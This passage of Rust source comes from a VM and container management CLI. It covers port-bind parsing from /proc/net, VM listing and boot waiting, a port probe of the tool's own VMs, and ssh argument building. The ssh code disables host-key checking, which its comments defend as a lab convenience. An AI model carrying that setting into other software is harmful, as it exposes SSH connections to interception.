        ("/proc/net/tcp6", "tcp", true),
        ("/proc/net/udp", "udp", false),
        ("/proc/net/udp6", "udp", false),
    ] {
        if let Ok(table) = std::fs::read_to_string(path) {
            parse_proc_net_binds(&table, proto, is_tcp, &mut m);
        }
    }
    m
}

/// Parses one `/proc/net/{tcp,tcp6,udp,udp6}` table into `proto/port -> addr`,
/// keeping only listening sockets: TCP in state `LISTEN` (`0A`), UDP unconnected
/// (no remote peer) — the set `ss -uln` reports. Addresses are decoded from the
/// kernel's hex into the SAME string form the `ss` parser produced (`0.0.0.0`,
/// `127.0.0.1`, `[::]`), so the downstream `vm reach` reader is untouched. Prefers
/// a non-loopback bind when a port has more than one listener. Pure — tested with
/// captured `/proc/net/*` samples.
fn parse_proc_net_binds(
    table: &str,
    proto: &str,
    is_tcp: bool,
    m: &mut std::collections::HashMap<String, String>,
) {
    // Linux socket state codes (same enum as TCP_* for every family in /proc).
    const TCP_LISTEN: u32 = 0x0A;
    // Skip the header row. Columns: `sl local_address rem_address st ...`.
    for line in table.lines().skip(1) {
        let cols: Vec<&str> = line.split_whitespace().collect();
        let (Some(local), Some(rem), Some(st)) = (cols.get(1), cols.get(2), cols.get(3)) else {
            continue;
        };
        let Ok(state) = u32::from_str_radix(st, 16) else {
            continue;
        };
        if is_tcp {
            // Only a socket in LISTEN is a published TCP port; an ESTABLISHED
            // connection to it is not something a VM "reaches".
            if state != TCP_LISTEN {
                continue;
            }
        } else {
            // UDP is connectionless: a "listening" publish is an unconnected
            // socket (no remote peer → the remote port is 0). A UDP socket with
            // a peer is an outbound flow, not a bound service, so it is skipped —
            // mirroring `ss -ul`, which lists only unconnected UDP sockets.
            let Some((_, rport)) = rem.rsplit_once(':') else {
                continue;
            };
            if !rport.bytes().all(|b| b == b'0') {
                continue;
            }
        }
        let Some((addr, port)) = decode_proc_local(local) else {
            continue;
        };
        insert_bind(m, format!("{proto}/{port}"), addr);
    }
}

/// Decodes a `/proc/net/*` `local_address` cell (`HEXADDR:HEXPORT`) into a
/// `(bind address string, host port)` pair. The address is 8 hex chars for IPv4,
/// 32 for IPv6, stored little-endian within each 32-bit word — which is why each
/// 4-byte group is reassembled with `to_le_bytes`. The port is big-endian. IPv6
/// is rendered bracketed (`[::]`, `[::1]`) to match exactly what `ss` printed, so
/// the caller's loopback/wildcard string comparisons keep working unchanged.
fn decode_proc_local(cell: &str) -> Option<(String, u16)> {
    let (hex_addr, hex_port) = cell.rsplit_once(':')?;
    let port = u16::from_str_radix(hex_port, 16).ok()?;
    let addr = match hex_addr.len() {
        8 => {
            let raw = u32::from_str_radix(hex_addr, 16).ok()?;
            std::net::Ipv4Addr::from(raw.to_le_bytes()).to_string()
        }
        32 => {
            let mut bytes = [0u8; 16];
            for (i, chunk) in hex_addr.as_bytes().chunks(8).enumerate() {
                let word = u32::from_str_radix(std::str::from_utf8(chunk).ok()?, 16).ok()?;
                bytes[i * 4..i * 4 + 4].copy_from_slice(&word.to_le_bytes());
            }
            format!("[{}]", std::net::Ipv6Addr::from(bytes))
        }
        _ => return None,
    };
    Some((addr, port))
}

/// Records a listener, preferring a non-loopback bind when a port already has a
/// loopback one: `vm reach` reads this to tell a host-only publish from a
/// VM-reachable one, so a port bound on both `127.0.0.1` and a gateway must count
/// as reachable.
fn insert_bind(m: &mut std::collections::HashMap<String, String>, key: String, addr: String) {
    m.entry(key)
        .and_modify(|cur: &mut String| {
            if cur == "127.0.0.1" && addr != "127.0.0.1" {
                *cur = addr.clone();
            }
        })
        .or_insert(addr);
}

/// `delonix vm reach` — how VMs reach container services. A published port is
/// reachable from a libvirt VM only if bound to an address the VM routes to
/// (the VM network gateway, e.g. `192.168.122.1`), not the safe-by-default
/// loopback. Surfaces the gap AND the exact fix, instead of leaving the user
/// with a silent "connection refused" from inside the VM.
/// The address a VM uses for a published port. A bind on every address is not one
/// a VM can type (#1767): with a libvirt network it is that network's gateway,
/// without one the VM is on the engine's own network and has the container itself.
fn reach_address(
    bound: &str,
    gateway: Option<&str>,
    container_ip: Option<&str>,
    host_port: &str,
    container_port: &str,
) -> String {
    if bound != "0.0.0.0" && bound != "*" {
        return format!("{bound}:{host_port}");
    }
    match (gateway, container_ip) {
        (Some(gw), _) => format!("{gw}:{host_port}"),
        (None, Some(ip)) => format!("{ip}:{container_port}"),
        (None, None) => format!("<address of this host>:{host_port}"),
    }
}

fn cmd_reach(_base: &std::path::Path) -> Result<()> {
    let gateways = libvirt_gateways();
    let binds = listening_binds();
    let gw = gateways
        .first()
        .cloned()
        .unwrap_or_else(|| "<vm-gateway>".into());

    let (_images, store) = super::util::open_stores()?;
    let mut reachable = output::Table::new(&["CONTAINER", "SERVICE", "ADDRESS (from a VM)"]);
    let mut hostonly = output::Table::new(&["CONTAINER", "HOST PORT", "BOUND TO"]);
    let (mut n_reach, mut n_host) = (0usize, 0usize);
    for c in store.list()? {
        for p in &c.ports {
            // The engine's parser, never `split(':').next()`: a spec carries its
            // host address (`127.0.0.1:8080:80/tcp`), so cutting at the FIRST colon
            // reads `127.0.0.1` as the host port and matches nothing — the same
            // trap `fmt_ports` documents having fallen into, in the table read
            // precisely to decide what a VM can reach. A spec the parser refuses
            // is skipped rather than guessed at.
            let Ok((_, hp, cp, proto)) = delonix_sdn::parse_publish_addr(p) else {
                continue;
            };
            match binds.get(&format!("{proto}/{hp}")).map(String::as_str) {
                // loopback only → not reachable from VMs
                Some("127.0.0.1") | Some("127.0.0.0") => {
                    n_host += 1;
                    hostonly.row(vec![
                        c.name.clone(),
                        format!("{hp}/{proto}"),
                        "127.0.0.1 (host only)".into(),
                    ]);
                }
                // bound to a routable address (gateway or 0.0.0.0) → reachable
                Some(addr) => {
                    n_reach += 1;
                    let shown = reach_address(
                        addr,
                        gateways.first().map(String::as_str),
                        c.ip.as_deref(),
                        &hp,
                        &cp,
                    );
                    reachable.row(vec![c.name.clone(), p.clone(), shown]);
                }
                // in the record but no live listener (container stopped) → skip
                None => {}
            }
        }
    }
    if !gateways.is_empty() {
        println!(
            "{}",
            super::po::tf(
                "VM network gateway(s): {gws}",
                &[("gws", &gateways.join(", "))]
            )
        );
    }
    if n_reach > 0 {
        println!();
        println!("{}", super::po::t("Reachable from VMs:"));
        reachable.print();
    }
    if n_host > 0 {
        println!();
        output::warn(super::po::t(
            "Published on loopback only — NOT reachable from VMs:",
        ));
        hostonly.print();
        println!(
            "{}",
            super::po::tf(
                "  fix: re-publish bound to the VM gateway — `delonix net ingress unpublish <c> <port>`, then `delonix net ingress publish <c> {gw}:<port>:<port>` (reachable from VMs on that network, not the external LAN). Name the address in the SPEC and not via DELONIX_PUBLISH_ADDR: the spec is recorded and survives a `container start`, the environment variable is not.",
                &[("gw", &gw)],
            )
        );
    }
    if n_reach == 0 && n_host == 0 {
        println!(
            "{}",
            super::po::t("no running container publishes a port — nothing for a VM to reach yet")
        );
    }
    Ok(())
}

/// A VM's state as text, without the raw enum `{:?}`: `Failed(137)` from
/// `Debug` would become "Failed(137)" — readable, but `Exited (137)` is the
/// vocabulary the rest of the CLI already uses (`container ps`). Pure.
/// `vm ls -o json` row (ADR-0005): stable keys mirroring the table columns, with
/// machine-friendly values (`ip`/`started_unix` as nullable raw, not `<none>`/a
/// human duration). `ports_open` present only with `--ports`.
#[derive(serde::Serialize)]
struct VmLsRow {
    name: String,
    vcpus: u32,
    memory: String,
    status: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    ip: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    started_unix: Option<u64>,
    role: String,
    gpu: String,
    /// Which VMM actually runs this VM. Decisive for what does and does not work
    /// on it (`--namespace` and the SDN are cloud-hypervisor only; snapshots are
    /// libvirt only) and, until now, invisible from any listing.
    backend: String,
    /// What the VM was built from, the file stem of its base disk. `vm ls` could
    /// show three stopped VMs and give no way to tell a TrueNAS appliance from a
    /// Proxmox one from a lab box.
    image: String,
    namespace: String,
    /// The network the VM is on (`delonix_compute::vm::attached_network`):
    /// for libvirt the one its domain names, `null` for a user-mode NIC. Never
    /// skipped, so a VM on no network reads as such and not as an old binary.
    network: Option<String>,
    created_unix: u64,
    #[serde(skip_serializing_if = "Option::is_none")]
    ports_open: Option<String>,
    /// The host ports this VM's record publishes and holds (ADR-0130), each
    /// canonical `addr:hostPort:guestPort/proto`; absent when none. Not
    /// `ports_open`, which is a live probe of the guest's listeners.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    published: Vec<String>,
    /// What a browser can open for this VM (ADR-0048); absent when nothing is.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    services: Vec<super::svc::SvcRow>,
    /// Only with `--credentials` (ADR-0048 D4).
    #[serde(skip_serializing_if = "Option::is_none")]
    credentials: Option<super::credentials::View>,
}

/// One `vm ls -o json` element, without the parts read from elsewhere
/// (`services`, from the proxy) or only asked of `ls` (`--credentials`,
/// `--ports`). `get vm <name> -o json` emits the same element, so the list and
/// the named read cannot drift into two shapes. **Pure.**
fn ls_row(vm: &delonix_compute::Vm) -> VmLsRow {
    VmLsRow {
        name: vm.name.clone(),
        vcpus: vm.vcpus,
        memory: vm.memory.clone(),
        status: vm_status_word(vm),
        ip: vm.ip.clone(),
        started_unix: vm.started_unix,
        role: vm_role(&vm.name).to_string(),
        gpu: fmt_vm_gpu(&vm.devices),
        backend: vm.backend.clone(),
        image: fmt_vm_image(&vm.disk),
        namespace: vm.namespace.clone(),
        network: delonix_compute::vm::attached_network(vm),
        created_unix: vm.created_unix,
        ports_open: None,
        published: vm.boot.published_ports.clone(),
        services: Vec::new(),
        credentials: None,
    }
}

/// `get vm <name…> -o json`: the `vm ls -o json` element of each named VM, in
/// the order asked, as the array ADR-0005 promises (one element for one name).
/// A name with no VM is the same not-found `describe` gives.
pub(crate) fn cmd_get_json(base: &std::path::Path, names: &[String]) -> Result<()> {
    let svc_index = super::svc::SvcIndex::load();
    let mut rows = Vec::with_capacity(names.len());
    for name in names {
        let vm = delonix_vm::status(base, name)?;
        let mut row = ls_row(&vm);
        row.services = svc_index.rows(&vm.name, &vm.namespace, vm.ip.as_deref());
        rows.push(row);
    }
    output::print_json(&rows)
}

/// IMAGE column: the base disk's file stem (`…/truenas-scale_25.10.qcow2` →
/// `truenas-scale_25.10`).
///
/// The stem and not the whole path: the path is long, identical in its first 40
/// characters for every VM on the host, and the part that differs is the end —
/// exactly the part a width-limited column drops.
fn fmt_vm_image(disk: &str) -> String {
    if disk.trim().is_empty() {
        return "-".to_string();
    }
    std::path::Path::new(disk)
        .file_stem()
        .map(|s| s.to_string_lossy().into_owned())
        .unwrap_or_else(|| disk.to_string())
}

/// What a listing says the VM is. Pure.
fn vm_status_word(vm: &delonix_compute::Vm) -> String {
    if vm.is_suspended() {
        return "Suspended".to_string();
    }
    fmt_vm_status(&vm.status)
}

fn fmt_vm_status(status: &delonix_model::records::Status) -> String {
    use delonix_model::records::Status as S;
    match status {
        S::Created => "Created".to_string(),
        S::Running => "Running".to_string(),
        S::Paused => "Paused".to_string(),
        S::Stopped => "Stopped".to_string(),
        S::Failed(code) => format!("Exited ({code})"),
        S::Crashed => "Dead".to_string(),
    }
}

// ---- Adapters for the unified `delonix workload` layer (ADR-0002, Phase 2a) ----
// Thin wrappers over the existing vm list/stop/rm APIs (mirror `vm ls`/`vm stop`/
// `vm rm`) so `cmd/workload.rs` can drive VMs uniformly. `vm ls` uses the stored
// records (not a per-VM `status()` reconcile), so this matches it exactly.

pub(crate) fn workload_rows() -> Result<Vec<super::workload::WorkloadRow>> {
    let base = state_root();
    let mut rows = Vec::new();
    for vm in delonix_vm::list(&base)? {
        rows.push(super::workload::WorkloadRow {
            kind: "vm",
            name: vm.name.clone(),
            status: vm_status_word(&vm),
            info: format!("{} vCPU, {}", vm.vcpus, vm.memory),
            namespace: vm.namespace.clone(),
        });
    }
    Ok(rows)
}

/// `true` if a VM with this exact NAME exists.
pub(crate) fn workload_owns(name: &str) -> Result<bool> {
    Ok(delonix_vm::list(&state_root())?
        .iter()
        .any(|v| v.name == name))
}

/// Says that a guest lost its power instead of shutting down. Not when the
/// caller asked for exactly that.
fn say_power_cut(name: &str, outcome: delonix_vm::StopOutcome, grace: std::time::Duration) {
    if outcome == delonix_vm::StopOutcome::PowerCut && !grace.is_zero() {
        eprintln!(
            "{}",
            super::po::tf(
                "the power of VM '{name}' was cut: its guest did not shut down (it has {secs}s; a paused one cannot answer), and what it had not written to disk is lost",
                &[("name", name), ("secs", &grace.as_secs().to_string())],
            )
        );
    }
}

pub(crate) fn workload_stop(name: &str) -> Result<()> {
    let grace = delonix_vm::DEFAULT_STOP_GRACE;
    let outcome = delonix_vm::stop_within(&state_root(), name, grace)?;
    say_power_cut(name, outcome, grace);
    // Echo the name on success, mirroring the native `vm stop` (whose CLI arm
    // prints it — `delonix_vm::stop` itself is silent).
    println!("{name}");
    after_stopped(&state_root(), name);
    Ok(())
}

pub(crate) fn workload_remove(name: &str, force: bool) -> Result<()> {
    let base = state_root();
    if force {
        delonix_vm::remove_force(&base, name)?;
    } else {
        delonix_vm::remove(&base, name)?;
    }
    println!("{name}");
    Ok(())
}

pub(crate) fn workload_describe(name: &str) -> Result<()> {
    cmd_describe(&state_root(), &[name.to_string()])
}

/// UPTIME column: "Up X" since the CURRENT boot (`started_unix`, distinct
/// from `created_unix` — see the field doc on `Vm` in `delonix-compute`), or
/// "-" for a stopped VM / an old record predating this field.
fn fmt_vm_uptime(started_unix: Option<u64>) -> String {
    match started_unix {
        Some(t) => format!(
            "Up {}",
            output::fmt_duration_secs(output::now_unix().saturating_sub(t))
        ),
        None => "-".to_string(),
    }
}

/// ROLE column: derived from the deterministic naming `cluster kubeadm` gives
/// its nodes (`vm_names` in `cmd/cluster.rs`: `<cluster>-cp<N>`/`<cluster>-w<N>`)
/// — no new state to keep in sync, just reading a convention the codebase
/// already committed to everywhere else (`cluster ls` derives similarly from
/// labels rather than its own store). A VM outside that convention (manifest/
/// `vm create` standalone) has no role to report — "-", not a guess.
/// The cluster a VM belongs to, and its role in it — the ONE place the
/// `<cluster>-cp<N>` / `<cluster>-w<N>` convention that `cluster kubeadm`
/// commits to is decoded.
///
/// Two readers share it: the ROLE column below, and cluster membership in
/// `kindmode::list`. The second was first written with its own copy of the
/// rules; two copies of a naming convention drift apart in silence, and no
/// test would have caught the disagreement because each copy would have
/// passed its own.
///
/// A name with no `-` at all (`cp1`) yields `None`: there is no cluster for it
/// to be a control-plane OF. That is stricter than reading the suffix alone,
/// and it is the point — a role without a cluster is not a role.
pub(crate) fn vm_cluster_member(vm_name: &str) -> Option<(&str, &'static str)> {
    let (prefix, suffix) = vm_name.rsplit_once('-')?;
    if prefix.is_empty() {
        return None;
    }
    let numbered = |n: &str| !n.is_empty() && n.chars().all(|c| c.is_ascii_digit());
    if let Some(n) = suffix.strip_prefix("cp") {
        if numbered(n) {
            return Some((prefix, "control-plane"));
        }
    }
    if let Some(n) = suffix.strip_prefix('w') {
        if numbered(n) {
            return Some((prefix, "worker"));
        }
    }
    None
}

fn vm_role(vm_name: &str) -> &'static str {
    vm_cluster_member(vm_name)
        .map(|(_, role)| role)
        .unwrap_or("-")
}

/// GPU column: count of PCI passthrough devices attached at boot (SR-IOV VFs
/// — see `VmConfig.devices`, overwhelmingly used for GPU passthrough in
/// practice; we don't claim to identify the device CLASS, just that
/// passthrough hardware is attached). "-" when none, so an all-dash column
/// (the common case, no GPU VMs) reads as "nothing to see" at a glance.
fn fmt_vm_gpu(devices: &[String]) -> String {
    match devices.len() {
        0 => "-".to_string(),
        n => format!("{n} dev"),
    }
}

/// Well-known ports worth a quick reachability check from `vm ls --ports`:
/// SSH (every VM), and the Kubernetes control-plane/kubelet/HTTP(S) ports a
/// cluster node commonly exposes. Deliberately small — this is a glance, not
/// a port scanner.
const PROBE_PORTS: &[u16] = &[22, 6443, 10250, 80, 443];

/// What the `PORTS` column says when there is no list of open ports to print.
/// Two different facts, and printing both as `-` is what #1133 was: `-` is an
/// ANSWER (nothing is listening), `?` is the absence of one.
const PORTS_NONE_ANSWERED: &str = "-";
const PORTS_COULD_NOT_ASK: &str = "?";

/// Probes `ports` on `ip` concurrently (one thread per port, short connect
/// timeout) and returns the ones that accepted a TCP connection. Zero new
/// dependencies: `TcpStream::connect_timeout` is std.
///
/// This runs in WHATEVER netns the calling process is in — which is the whole
/// point of [`fmt_open_ports`] choosing the process.
fn tcp_open_ports(ip: &str, ports: &[u16], timeout: std::time::Duration) -> Vec<u16> {
    use std::net::{SocketAddr, TcpStream, ToSocketAddrs};
    let handles: Vec<_> = ports
        .iter()
        .filter_map(|&port| {
            let addr: SocketAddr = (ip, port).to_socket_addrs().ok()?.next()?;
            Some((
                port,
                std::thread::spawn(move || TcpStream::connect_timeout(&addr, timeout).is_ok()),
            ))
        })
        .collect();
    let mut open: Vec<u16> = handles
        .into_iter()
        .filter_map(|(port, h)| h.join().ok().filter(|&ok| ok).map(|_| port))
        .collect();
    open.sort_unstable();
    open
}

/// `delonix probe-ports` (hidden) — [`tcp_open_ports`] as a process, so the
/// probe can be run somewhere this one cannot reach. Prints the open ports
/// comma-separated (nothing at all when none answered), which is what
/// [`ports_from_probe_output`] reads back.
pub(crate) fn run_probe_ports(ip: &str, ports: &str, timeout_ms: u64) -> Result<()> {
    let ports: Vec<u16> = ports
        .split(',')
        .filter_map(|p| p.trim().parse().ok())
        .collect();
    let open = tcp_open_ports(ip, &ports, std::time::Duration::from_millis(timeout_ms));
    println!("{}", join_ports(&open));
    Ok(())
}

/// The open ports as the column prints them: a comma-separated list, or the
/// empty string when none answered. One place, so the process that probes and
/// the process that reads agree.
fn join_ports(open: &[u16]) -> String {
    open.iter()
        .map(u16::to_string)
        .collect::<Vec<_>>()
        .join(",")
}

/// Reads back what [`run_probe_ports`] printed. `None` when the output is not a
/// port list at all — a probe that printed a panic, or nothing: that is "could
/// not ask", never "nothing answered".
fn ports_from_probe_output(stdout: &str) -> Option<Vec<u16>> {
    let line = stdout.lines().next_back().unwrap_or("").trim();
    if line.is_empty() {
        return Some(Vec::new());
    }
    line.split(',')
        .map(|p| p.trim().parse::<u16>().ok())
        .collect()
}

/// The `PORTS` column for one VM — probed FROM WHERE THAT VM'S NETWORK IS.
///
/// **This is the half #1133 was missing.** A cloud-hypervisor VM sits on a
/// bridge inside the ingress holder's own netns, and this process has no route
/// to that range at all — the same finding already recorded above
/// `holder_netns_wrap` in `cmd_ssh`, where `vm ssh` got "No route to host" for
/// a VM the engine's own ARP probe had just called reachable. The probe used to
/// run here regardless, so every port of every CH VM read closed and the column
/// printed `-`: not a measurement, a measurement of the wrong namespace.
///
/// So the netns decides the process:
///
///   * **libvirt `nat`/`bridge`** — the VM is on `virbr0`/a host bridge, which
///     IS in this netns. Probe here, in-process, as before.
///   * **cloud-hypervisor** — probe through `nsenter` into the holder, the same
///     wrap `vm ssh` puts in front of `ssh`.
///   * **cloud-hypervisor, holder down** — there is nowhere to probe FROM. The
///     answer is `?`, not `-`: see [`PORTS_COULD_NOT_ASK`] and the same
///     tri-state discipline in `delonix_sdn::infra::sdn_reachable`.
fn fmt_open_ports(vm: &delonix_compute::Vm) -> String {
    let Some(ip) = vm.ip.as_deref() else {
        // Still booting: no address to probe. Not a failure to ask — there is
        // genuinely nothing listening at an address the VM does not have.
        return PORTS_NONE_ANSWERED.to_string();
    };
    let timeout = std::time::Duration::from_millis(300);
    ports_column(if vm.backend == "cloud-hypervisor" {
        probe_ports_in_holder(ip, PROBE_PORTS, timeout)
    } else {
        // libvirt `nat`/`bridge`: the VM is on a bridge in THIS netns, so the
        // probe runs here and always has an answer to give.
        Some(tcp_open_ports(ip, PROBE_PORTS, timeout))
    })
}

/// Turns a probe's result into the `PORTS` cell — the whole of #1133 in three
/// lines. `None` (the probe could not be run where the VM is) is `?`, and an
/// empty list (it ran, nothing accepted) is `-`. Collapsing the two is what
/// made a serving cloud-hypervisor VM read as closed.
fn ports_column(probed: Option<Vec<u16>>) -> String {
    match probed {
        None => PORTS_COULD_NOT_ASK.to_string(),
        Some(open) if open.is_empty() => PORTS_NONE_ANSWERED.to_string(),
        Some(open) => join_ports(&open),
    }
}

/// Runs the probe inside the ingress holder's netns: `nsenter … -- <delonix>
/// probe-ports --ip … --ports …`, the same shape `spawn_proxy` uses to put the
/// L7 proxy there. `None` whenever the question could not be ASKED — the holder
/// is down (`infra_join_argv` says so), `nsenter` is missing, or the child did
/// not print a port list.
fn probe_ports_in_holder(
    ip: &str,
    ports: &[u16],
    timeout: std::time::Duration,
) -> Option<Vec<u16>> {
    let join = delonix_sdn::infra::infra_join_argv()?;
    let exe = delonix_node::own_exe().ok()?;
    let mut argv: Vec<String> = join;
    argv.push(exe.to_string_lossy().into_owned());
    argv.push("probe-ports".into());
    argv.push("--ip".into());
    argv.push(ip.to_string());
    argv.push("--ports".into());
    argv.push(
        ports
            .iter()
            .map(u16::to_string)
            .collect::<Vec<_>>()
            .join(","),
    );
    argv.push("--timeout-ms".into());
    argv.push(timeout.as_millis().to_string());
    let out = std::process::Command::new(&argv[0])
        .args(&argv[1..])
        .stdin(std::process::Stdio::null())
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    ports_from_probe_output(&String::from_utf8_lossy(&out.stdout))
}

/// `vm describe` — human-readable detail, `kubectl describe` style.
///
/// Uses `delonix_vm::status` (not the raw record): reconciles liveness/IP with
/// the backend, so what you read is the LIVE state and not the last one that
/// got saved. It's the difference between "says it's Running" and "is Running".
/// Waits (with a spinner) for the VM to get an IP — the sign the network came
/// up and the boot advanced. Only makes sense in modes with a visible IP (CH,
/// or libvirt nat/bridge); in user-mode (libvirt session, SLIRP) there's never
/// an IP, so it warns and points to the console instead of waiting in vain.
///
/// "Has an IP" is only the whole answer where the address was OBSERVED. On
/// Cloud Hypervisor it is computed from the MAC before the guest runs (see
/// [`delonix_vm::ip_is_predicted`]), so this used to return in ~60ms announcing
/// a VM that never booted, with `--boot-timeout` having nothing to spend
/// itself on — measured, on an image whose firmware fails before the kernel.
/// There the address is the START of the question and the answer is an ARP
/// probe on the SDN.
///
/// A deadline that passes without the VM answering is an ERROR (DX-8503, exit
/// 124), not a warning: `--wait` is the flag a script uses to know the VM is
/// usable, and a `0` there let the next step run against a guest that never
/// booted. The VM is left running — the timeout may just be too short — and
/// the message says so. The two outcomes that make no claim (user-mode
/// networking, and an address this host cannot probe) stay successes.
fn wait_for_boot(base: &std::path::Path, name: &str, timeout: std::time::Duration) -> Result<()> {
    let start = std::time::Instant::now();
    let deadline = start + timeout;
    let frames = ['⠋', '⠙', '⠹', '⠸', '⠼', '⠴', '⠦', '⠧', '⠇', '⠏'];
    let tty = super::output::color_enabled();
    let mut i = 0usize;
    // The address that exists but has never answered — decides which sentence
    // the timeout gets to print. "Still booting" is the right thing to say to
    // someone with no IP yet; to someone whose VM is running at a silent
    // address it hides the one fact that matters.
    let mut silent_at: Option<String> = None;
    loop {
        if let Ok(vm) = delonix_vm::status(base, name) {
            if let Some(ip) = vm.ip.clone().filter(|s| !s.is_empty()) {
                let up = if delonix_vm::ip_is_predicted(&vm) {
                    // Sliced rather than handed the whole remaining budget so
                    // the spinner keeps turning and the outer deadline stays
                    // the one in charge.
                    match delonix_sdn::infra::sdn_reachable(
                        &vm.network,
                        &ip,
                        &vm.mac,
                        std::time::Duration::from_secs(2),
                    ) {
                        Some(true) => true,
                        Some(false) => {
                            silent_at = Some(ip.clone());
                            false
                        }
                        // Cannot ask (holder down, no `ip(8)`) — and the reason
                        // will not change by asking again. Say so instead of
                        // spending the timeout, and instead of claiming either.
                        None => {
                            if tty {
                                eprint!("\r\x1b[K");
                            }
                            super::output::info(&super::po::tf(
                                "vm '{name}' started — ip {ip}, which could not be verified from here",
                                &[("name", name), ("ip", &ip)],
                            ));
                            return Ok(());
                        }
                    }
                } else {
                    true
                };
                if up {
                    if tty {
                        eprint!("\r\x1b[K");
                    }
                    super::output::info(&super::po::tf(
                        "vm '{name}' is up — ip {ip}",
                        &[("name", name), ("ip", &ip)],
                    ));
                    return Ok(());
                }
            }
            // libvirt user-mode never gives an IP: after a short start, steer
            // toward the console instead of waiting the whole timeout in vain.
            // `vm.tap` records the EFFECTIVE mode (the engine may default to
            // nat) — a nat/bridge VM legitimately takes tens of seconds to get
            // its DHCP lease, so only user-mode short-circuits here.
            if vm.backend.contains("libvirt")
                && vm.tap == "user"
                && vm.ip.is_none()
                && start.elapsed() >= std::time::Duration::from_secs(3)
            {
                if tty {
                    eprint!("\r\x1b[K");
                }
                super::output::info(&super::po::tf(
                    "vm '{name}' started (user-mode network, no reachable IP) — `delonix vm console {name}` to log in",
                    &[("name", name)],
                ));
                return Ok(());
            }
        }
        if std::time::Instant::now() >= deadline {
            if tty {
                eprint!("\r\x1b[K");
            }
            let why = match &silent_at {
                Some(ip) => super::po::tf(
                    "vm '{name}' is running but never answered at {ip} — that address is computed from the MAC, not observed, so it exists whether or not the guest booted; `delonix vm console {name}` to watch the boot",
                    &[("name", name), ("ip", ip)],
                ),
                None => super::po::tf(
                    "vm '{name}' still booting after the timeout — `delonix vm console {name}` to watch",
                    &[("name", name)],
                ),
            };
            return Err(Error::coded(8503, Error::Timeout(why)));
        }
        if tty {
            eprint!(
                "\r\x1b[K{} {}",
                frames[i % 10],
                super::po::tf("booting '{name}'...", &[("name", name)])
            );
            use std::io::Write;
            let _ = std::io::stderr().flush();
        }
        i += 1;
        std::thread::sleep(std::time::Duration::from_millis(400));
    }
}

/// A VM in a named namespace is isolated by the same nftables chains as a
/// container, on the same bridge — so it depends on `br_netfilter` the same way
/// and is refused the same way (DX-6305, decision D5). The holder is brought up
/// first because the sysctl is per network namespace and only the holder can
/// answer; a holder that cannot come up makes this «could not ask», and the
/// create that follows fails on its own with the real reason.
fn refuse_inert_vm_isolation(namespace: Option<&str>, backend: Option<&str>) -> Result<()> {
    // libvirt enforces namespace isolation by a dedicated per-namespace NAT
    // network (ADR-0086 D7), not the SDN — so the SDN's br_netfilter readiness,
    // which this guard checks, does not gate it. (For `auto`/cloud-hypervisor
    // the SDN IS the dataplane, so the guard still applies.)
    if backend == Some("libvirt") {
        return Ok(());
    }
    let Some(namespace) = namespace.filter(|n| !n.is_empty() && *n != "default") else {
        return Ok(());
    };
    if delonix_sdn::infra::ensure_up().is_err() {
        return Ok(());
    }
    super::container::refuse_if_namespace_isolation_inert(namespace)
}

/// `delonix vm vnc <name>` — the VNC address of a graphical VM (created with
/// `--vnc`, libvirt backend). Cloud Hypervisor has no display — in that case
/// it points to `vm console` (serial). Opens no client; prints the address
/// for the user to connect with their own (`vncviewer`, Remmina, ...).
/// Is this a literal address rather than a VM name? Deliberately narrow: an
/// IPv4 literal, or anything with a dot or colon in it (a hostname, an IPv6).
/// `valid_vm_name` forbids `/` and control characters but ALLOWS dots, so a VM
/// could in principle be called `a.b` — that is why the store is consulted
/// FIRST and this only decides what to do when the store has nothing.
fn looks_like_address(s: &str) -> bool {
    s.contains(':') || s.split('.').count() > 1
}

/// `vm ssh` — go to a VM by name (the record holds its IP) or straight to an
/// address.
///
/// Why the engine and not "just type ssh": the IP is the thing the user does not
/// have. It lives in the record, it is only learnt well after `create` (a nat VM
/// gets its DHCP lease late), and the default account is `delonix` — not the
/// distro's own (`ubuntu`, `rocky`, `debian`), which EXISTS and does not carry
/// the key, so guessing it answers `Permission denied (publickey)` and reads
/// like a broken key instead of a wrong name.
///
/// `exec`s: this is a shortcut for a shell, so `ssh` inherits the terminal
/// whole. Nothing to do after it returns.
///
/// The full argv `cmd_ssh` execs — pure and testable on its own, because the
/// thing `exec()` swallows (a wrong flag order, a missing `--`) only shows up
/// as "No route to host" or a shell that eats the wrong token, never as a
/// compile error. `holder_netns_wrap`, when given, is prefixed whole in
/// front of `ssh` ([`delonix_sdn::infra::infra_join_argv`]'s own shape,
/// already ending in its OWN `--`): nothing below it changes depending on
/// whether the wrap is there.
fn ssh_argv(
    holder_netns_wrap: Option<&[String]>,
    identities: &[std::path::PathBuf],
    user: &str,
    host: &str,
    command: &[String],
) -> Vec<String> {
    let mut argv: Vec<String> = holder_netns_wrap
        .map(<[String]>::to_vec)
        .unwrap_or_default();
    argv.push("ssh".to_string());
    if holder_netns_wrap.is_some() {
        // In the holder's user namespace every root-owned file reads as
        // `nobody`, and ssh refuses a configuration it owns neither as root nor
        // as itself: any system-wide drop-in (systemd 256 ships one) ended the
        // connection before it began (#1765). What matters is passed below.
        argv.extend(["-F".to_string(), "none".to_string()]);
    }
    for key in identities {
        argv.push("-i".to_string());
        argv.push(key.to_string_lossy().into_owned());
    }
    // A VM is recreated at the same address all the time; a changed host key is
    // the NORM here, not an attack, and refusing to connect over it would make
    // this shortcut useless. Said out loud rather than hidden: this is a lab
    // convenience, and `delonix vm ssh` is not the tool for a host you do not
    // own.
    argv.extend([
        "-o".to_string(),
        "StrictHostKeyChecking=no".to_string(),
        "-o".to_string(),
        "UserKnownHostsFile=/dev/null".to_string(),
        "-o".to_string(),
        "LogLevel=ERROR".to_string(),
    ]);
    // `--` before the destination: a name starting with `-` would otherwise be
    // read as an option (the same defence the `ssh`/`scp` of `cluster apply`
    // got in the first security audit). This is `ssh`'s OWN `--`, not the
    // wrap's — `nsenter` already closed its own option parsing before `ssh`
    // ever appears in the argv.
    argv.push("--".to_string());
    argv.push(format!("{user}@{host}"));
    argv.extend(command.iter().cloned());
    argv
}

/// The identity files `ssh` tries on its own, in its own order (`ssh -v` lists
/// them), under `home` — only those that exist, so `ssh` does not warn about the
/// rest.
///
/// Needed because inside the holder's user namespace `ssh` runs as uid 0, and
/// OpenSSH expands `~` from the password entry of its uid, not from `$HOME`: it
/// looked in `/root/.ssh`, which it cannot even open, and never offered the
/// caller's key — `Permission denied (publickey)` against a VM that has that key
